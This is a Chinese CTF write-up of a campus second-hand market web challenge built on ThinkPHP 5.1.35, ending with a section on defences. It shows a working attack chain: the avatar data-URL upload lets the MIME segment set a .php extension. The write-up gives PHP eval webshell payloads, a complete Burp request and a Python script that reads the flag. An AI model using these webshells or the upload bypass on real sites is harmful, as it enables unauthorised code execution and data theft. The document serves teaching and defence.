---
title: 【CTF】Web 实战：校园二手交易市场（base64 头像上传拿 shell）Writeup
date: 2026-12-09 15:20:00
tags:
  - CTF
  - Web
  - 文件上传
  - ThinkPHP
categories:
  - CTF
---

# 校园二手交易市场 Writeup

| 项目 | 内容 |
| --- | --- |
| 题目名 | xxx二手交易市场 |
| 分类 | WEB |
| 分值 | 30 分 / 5 金币 |
| 靶机 | `http://160.202.254.160:14085` |
| 最终 flag | `flag{faecf0ac725a3c6cc5ba318cbf1cd4b4}` |

## 写在前面

- 洞是**应用层代码缺陷**，不是框架 0day，别一上来就想着打 ThinkPHP 的历史 RCE；
- 攻击面是一个**完整的业务系统**（注册、登录、发布商品、上传图片、个人中心），得像渗透一样一寸寸摸，而不是像做套路题那样直接瞄准某个参数。

整条链路最后落在：**注册 → 登录 → 摸上传点 → 头像 base64 上传的后缀失控 → webshell → 读 flag**。下面按实际打的过程写，死胡同也全留着。

---

## 0x01 指纹与第一轮排雷

### 先看首页响应头

```
Server: nginx/1.18.0
X-Powered-By: PHP/7.3.22
Set-Cookie: PHPSESSID=...; path=/
```

PHP 7.3 + nginx。首页本身是一个完整的二手交易市场（轮播图、商品列表、公告、登录注册），明显是整站应用。

### 触发报错拿框架版本

首页本身不报框架信息，但乱传参数会：

```
GET /sale/goods?id=57'
→ 500，ThinkPHP 报错页
→ <span>ThinkPHP</span> <span>V5.1.35 LTS</span>
```

**ThinkPHP V5.1.35 LTS**。这个版本号很重要：

- 2018 年 12 月那个著名的 TP5 RCE（`?s=index/\think\app/invokefunction&...`）**已修复**（5.1.31 就修了）；
- 5.1.35 是 LTS 版本，框架层已知洞基本收口；
- 结论：**主攻应用层，框架碰运气的 payload 全丢掉**。

> **知识点 1：报错页是版本指纹的富矿**
> 首页正常时啥都看不到，但让程序异常就能钓出框架、版本号、部分堆栈。乱传参数（引号、字母、数组）是最便宜的探针。注意本题异常详情被关了（只显示"页面错误！请稍后再试～"），但**框架名和版本号还在版权栏里**——出题人常漏这个。

### 排雷清单（全灭，但必须记录）

| 试了什么 | 结果 |
| --- | --- |
| `/sale/goods?id=57'`、`and 1=1`、`' and '1'='1`、双引号、括号 | 全部 500，且响应大小恒定 6642 字节 |
| `/notice/1'` | 200，落到自定义 404 模板 |
| `/admin`、`/install` | 200 + 自定义 404 模板（同 2748 字节） |
| `/runtime/log/202512/09.log`、`/composer.json`、`/www.zip`、`/.git/HEAD`、`/.DS_Store` | 自定义 404 或首页兜底，无泄露 |

**id 全 500 的判读**：`57` 正常 200，任何非数字都是 500——这是 ThinkPHP 参数化查询 + 拿到空结果后代码访问空对象报错的特征，`and 1=1` 和 `and 1=2` **响应完全一样**，连布尔盲注的边都不沾。SQL 注入这条路直接放弃。

> **知识点 2：怎么快速判"注不进去"**
> 三板斧：① 真假条件的响应是否**有差异**（布尔盲注的基础）；② 是否存在**报错回显**（报错注入的基础）；③ 是否有**时间差**（延时盲注的基础）。三个都没有，而且所有非法输入都返回**同一个错误页**，基本可以断定是参数化查询，别恋战。

---

## 0x02 注册与登录：验证码怎么过

登录/注册页都有 4 位验证码，图片接口 `/vcode`（ThinkPHP think-captcha，验证码绑定 session）。

我的做法：

1. 请求 `/vcode` 拿到验证码 PNG（**同一个 cookie jar**，验证码是 session 级的）；
2. 用 AI 视觉模型识别图片内容（第一次识别错了一个字符，报"验证码错误"，重新拉一张再试就过了）；
3. `POST /reg`：`username / password / repassword / vcode`，JSON 返回 `{"code":1,"msg":"注册成功!"}`；
4. `POST /login`（再取一次新验证码）：`{"code":1,"msg":"登录成功！"}`，跳转 `/User`。

注册的账号：`ctfuser9 / Ctf123456`。

> **知识点 3：验证码识别失败不要怀疑流程**
> "验证码错误"≠ 接口有问题，先重新拉图重识别。think-captcha 的字符有扭曲和干扰线，4 位里错 1 位很常见。识别成功一次后，注册和登录各用一张新图即可。

---

## 0x03 第一个上传点：发布二手 `/sale/addGood`

登录后访问 `/sale/add`，是一个 multipart 表单，文件字段有 `cover`（封面）和 `imglist[]`（轮播图）。前端 JS 直接把整个 FormData POST 到 `/sale/addGood`。

先用**正常 jpg** 跑通流程：上传成功，商品入库（id=61，"正在审核"）。去 `/User` 个人中心翻商品图路径，摸清**存储规则**：

```
/Uploads/goods/20261209/9d195fa5b1451f8a2e8da669c00bcea4.jpg
```

**日期目录 + 32 位 md5 + 原文件后缀**——标准的 ThinkPHP `move()` 默认命名。

### 后缀探测

同一个接口换不同后缀重传（结果来自实测）：

| filename | 服务端响应 |
| --- | --- |
| `t.php` / `t.pHp` / `t.phar` / `t.shtml` | `上传文件后缀不允许` |
| `t.php.jpg` | **添加商品成功**（id=62） |
| `t.png` | 添加商品成功（id=63） |

大小写（`pHp`）也被拦，说明校验时做了小写归一（或干脆是白名单）。

### 双后缀为什么没用

` t.php.jpg` 虽然传上去了，但去 `/User` 一看路径：

```
/Uploads/goods/20261209/56ed0bebb46888c75afd5ddd37133f4d.jpg
```

存盘时**只取了最后一个后缀 `.jpg`**。这就是 ThinkPHP `File::move()` 的默认行为：`pathinfo(原文件名)['extension']` 决定保存后缀——"php.jpg" 的 extension 是 `jpg`。双后缀绕过在"校验后缀 == 存盘后缀"的框架默认存储规则下**天然无效**。

这个上传点判定：**堵死，换下一个**。

> **知识点 4：传"成功"≠ 绕过成功**
> 判断上传绕过是否成立，唯一标准是**落盘文件能不能按你想要的方式被访问/解析**。校验通过只说明进去了，存盘规则（重命名、后缀截取、内容检查）才是第二道墙。每传一次，都要去把真实落盘路径翻出来看一眼。

---

## 0x04 关键点：个人中心「修改头像」`/user/upload`

翻 `/User` 页面的 JS，发现三个可疑接口：

```
user/uploadCert   —— 实名认证上传（multipart）
user/saveinfo     —— 保存资料
/user/upload      —— 修改头像，POST 一个字段 image
```

其中头像上传的前端逻辑很特别——不是文件上传，是 **cropper 裁剪后转 base64 dataURL 直接 POST**：

```javascript
var data = result.toDataURL('image/jpeg')   // "data:image/jpeg;base64,/9j/4AAQ..."
$.ajax({ url:"/user/upload", data:{ 'image': data }, ... })
```

### 先用合法请求摸规则

POST `image=data:image/jpeg;base64,<正常图>`：

```json
{"code":1,"msg":"保存成功!","data":"/Uploads/heads/48474759fd714aef.jpeg"}
```

两个关键信息：

1. 落盘目录是 `/Uploads/heads/`，文件名是 md5；
2. **落盘后缀 `.jpeg` 正好等于 dataURL 里的 MIME 段 `image/jpeg`**。

也就是说：**服务端把 dataURL 的 MIME 类型直接当成了文件后缀**。而 dataURL 是客户端提交的字符串，MIME 段想写什么写什么。

> **知识点 5：dataURL 上传为什么高危**
> multipart 上传时，`$_FILES` 至少还带着 `type`、`name` 等半结构化信息，开发者多少会想起来校验；而 base64 dataURL 上传往往走 `file_put_contents` 这类"裸写"路径，后端常见的偷懒写法是：
> ```php
> preg_match('/data:image\/(\w+)/', $input, $m);
> $ext = $m[1];                       // 后缀直接取自客户端可控的 MIME 段
> file_put_contents('Uploads/heads/'.md5(time()).'.'.$ext, base64_decode($data));
> ```
> 校验、后缀、内容三道门全在客户端手里。

### 换 MIME，一击命中

```python
# payload 头
image = "data:image/php;base64," + b64encode(b'GIF89a\n<?php echo "PWNED_OK"; @eval($_REQUEST["c"]); ?>\n')
```

响应：

```json
{"code":1,"msg":"保存成功!","data":"/Uploads/heads/be2799f484d91cd2.php"}
```

访问 `http://.../Uploads/heads/be2799f484d91cd2.php`：

```
GIF89a
PWNED_OK
```

**webshell 落地。** 全程没有碰任何后缀黑名单——这个接口压根就没查。

---

## 0x05-1 python代码 拿 flag

webshell 是 `@eval($_REQUEST["c"])`，用 GET 传 PHP 代码：

```php
// 第一发：先看根目录和 web 根
print_r(scandir('/'));print_r(scandir('/var/www/html'));
```

`/var/www/html` 目录列表里赫然有个 `flag`：

```
[13] => flag
[14] => index.php
[15] => public
```

第二发直接读：

```php
echo file_get_contents('/var/www/html/flag');
```

```
flag{faecf0ac725a3c6cc5ba318cbf1cd4b4}
```
## 0x05-2 webshell工具-蚁剑 拿 flag
利用burpsuite 将post body内容改成一句话木马的加密值直接send，然后利用antsword将地址直连就可以看到很多的目录以及flag文件。

发送报文要进行URL编码：data:image/php;base64,PD9waHAgZXZhbCgkX1BPU1RbImNtZCJdKTs/Pg==
```burpsuite 发送报文
POST /user/upload HTTP/1.1
Host: 160.202.254.160:14085
Content-Length: 76
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0
Accept: application/json, text/javascript, */*; q=0.01
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Origin: http://160.202.254.160:14085
Referer: http://160.202.254.160:14085/user
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Cookie: PHPSESSID=7e0ffdb878f5e5f4daf6961e09d0ac3b
Connection: keep-alive

image=data%3Aimage%2Fphp%3Bbase64%2CPD9waHAgZXZhbCgkX1BPU1RbImNtZCJdKTs/Pg==
```

```burpsuite 响应报文
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Wed, 09 Dec 2026 06:39:11 GMT
Content-Type: application/json; charset=utf-8
Connection: keep-alive
X-Powered-By: PHP/7.3.22
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Length: 98

{"code":1,"msg":"保存成功!","data":"\/Uploads\/heads\/17df1894593c4611.php","url":"","wait":3}
```


> **知识点 6：webshell 落地后的动作顺序**
> ① `scandir` web 根 → ② 看配置文件（ThinkPHP 的 `config/database.php`，能拿到数据库凭据）→ ③ 找 flag。本题 flag 就摆在 web 根目录，第二发就收工。真实场景里还应该看看数据库、环境变量（`getenv`）、计划任务，flag 不一定在文件里。

---



## 0x06 踩坑实录（过程性问题，比技巧更值钱）

### 坑 1：所有靶机交互脚本的 stdout 被吞

本机 Windows 下跑 Python/curl 脚本，终端输出经常整个消失——脚本明明执行了，就是看不到结果。**对策：一切结果落盘再读**（脚本里把响应写文件，异常也写文件），从"看输出"改成"读文件"，效率立刻恢复正常。这是 Windows 环境做 CTF 自动化的老毛病，建议写脚本时就按"落盘优先"设计。

### 坑 2：连续请求会随机卡死，一度误判为服务器反制

批量探测脚本经常"跑一两个请求就没下文"。排查后发现是**工具层的问题**（部分调用超时被杀）叠加服务端偶发慢响应。**对策：重要请求改成单发，一次一个工具调用**；把批量脚本改成"断点续跑"（结果逐条落盘，重跑时跳过已完成的）。

### 坑 3：`@eval` 把语法错误也吞了

第一发 `scandir` payload 没回显，以为是命令没执行。其实是我拼串时多做了一层 shell 风格转义，eval 里语法错误被 `@` 静默了。**对策：webshell 里别用 `@` 抑制，或者调试期改用不带 `@` 的版本**——"没输出"和"报了错但你看不见"是两种完全不同的状态。

### 坑 4：双后缀白高兴一场

` t.php.jpg` 返回"添加商品成功"的那一秒以为结束了，翻出落盘路径才发现被改名成 `md5.jpg`。教训：**任何上传绕过，成功判据只有一个——落盘路径的实际形态**，服务端的"成功"消息不作数。

---

## 0x07 完整 Payload 汇总

### 关键请求（python + cookie jar 复现）

```python
# 1. 注册/登录后，头像上传点
import base64, urllib.request, urllib.parse

shell = b'GIF89a\n<?php echo "PWNED_OK"; @eval($_REQUEST["c"]); ?>\n'
image = 'data:image/php;base64,' + base64.b64encode(shell).decode()
body  = urllib.parse.urlencode({'image': image}).encode()
req   = urllib.request.Request('http://target/user/upload', data=body)
# → {"code":1,"data":"/Uploads/heads/xxxx.php"}

# 2. 命令执行
code = "echo file_get_contents('/var/www/html/flag');"
url  = 'http://target/Uploads/heads/xxxx.php?c=' + urllib.parse.quote(code)
# → flag{faecf0ac725a3c6cc5ba318cbf1cd4b4}
```

### 链路图

```
指纹(ThinkPHP 5.1.35) → 排雷(注入/泄露全灭)
        ↓
注册+登录(验证码 AI 识别)
        ↓
发布上传 /sale/addGood → 后缀校验+md5重命名 → 死路
        ↓
个人中心头像 /user/upload → base64 dataURL
        ↓
MIME 段控制落盘后缀: data:image/php → .php
        ↓
webshell → scandir → /var/www/html/flag → flag
```

---

## 0x08 知识点总表

| # | 知识点 | 说明 | 本题体现 |
| --- | --- | --- | --- |
| 1 | 报错页指纹 | 异常页版权栏暴露框架与版本 | `ThinkPHP V5.1.35 LTS` |
| 2 | 注入可行性三判 | 布尔/报错/延时三无 → 参数化，弃 | `id` 参数全 500 |
| 3 | think-captcha | 验证码绑定 session，需同 cookie | 注册登录各过一码 |
| 4 | 上传成功判据 | 校验通过≠绕过成功，看落盘形态 | `t.php.jpg` → `md5.jpg` |
| 5 | ThinkPHP move() | 存盘后缀取自原文件名最后一个后缀 | 双后缀失效 |
| 6 | dataURL 上传 | 后缀取自客户端可控 MIME 段 | `data:image/php` |
| 7 | webshell 动作顺序 | scandir → 配置 → flag | 第二发出 flag |
| 8 | 业务面全量翻查 | 所有"上传/保存"接口都过一遍 | 头像接口才是洞 |

---

## 0x09 防御视角：这个站该怎么修

站在甲方/开发角度，这题每一层都能堵：

1. **dataURL 上传必须服务端定死扩展名**
   - 头像本来就是图片，扩展名直接写死 `.jpg`，MIME 段只用于解析、**绝不参与命名**；
   - 更彻底：不接受 base64 上传，或对解码后的二进制用 `finfo_buffer`/`exif_imagetype` 做**内容级白名单**（JPEG/PNG/GIF 魔数）。

2. **上传目录禁止执行**
   - nginx 加一段：`location ~* ^/Uploads/.*\.(php|phtml|php5)$ { deny all; }`；
   - 或把上传目录挪出 web 根，经脚本鉴权后转发。
   - 这是最后的保险丝——即使绕过了后缀校验，文件也起不来。

3. **发布上传沿用服务端白名单**
   - 扩展名 + 文件头双校验，重命名保留随机名，不给"原名映射"留机会。

4. **验证码之外加登录风控**
   - 本题任意人可注册即可拿上传权限，生产站应加实名/邮箱验证等门槛（当然这也只是提高成本）。

5. **关掉生产环境的一切调试回显**
   - 异常页只留"系统繁忙"，框架名、版本号都别出现；
   - `composer.json`、`.git`、`runtime/` 挪出 web 根，nginx 显式 deny。

6. **纵深：文件监控**
   - `Uploads` 目录出现非图片后缀（php/phtml）即告警，本题的 webshell 在落盘那一秒就该被发现。

---

## 0x10 小结

一句话总结：**整站型 Web 题别急着打注入，先把"所有能让服务器为你写文件的地方"列成清单，一个一个摸清校验逻辑和落盘规则——校验在黑名单里找漏，校验在客户端里直接没有。**

这题的胜负手不在任何"高级技巧"，而在两个基本功：

- 摸规则：先用**完全合法**的请求把"文件名怎么起、后缀从哪来"看清楚，再动手；
- 换思路：`addGood` 死了不恋战，转头翻 `/User` 的 JS，三个接口里挑出真正没校验的那一个。

真实站点和靶场的区别就在这——靶场的洞在出题人画好的路上，真实站点的洞藏在开发自己都没意识到的"顺手写法"里（比如把 dataURL 的 MIME 直接当扩展名）。

---

## 参考

- ThinkPHP 5.1 `think\File` / `think\file\UploadedFile::move()` 存储命名规则
- PHP 手册：`finfo_buffer`、`exif_imagetype`（内容级文件类型校验）
- owasp Unrestricted File Upload（文件上传防御清单）
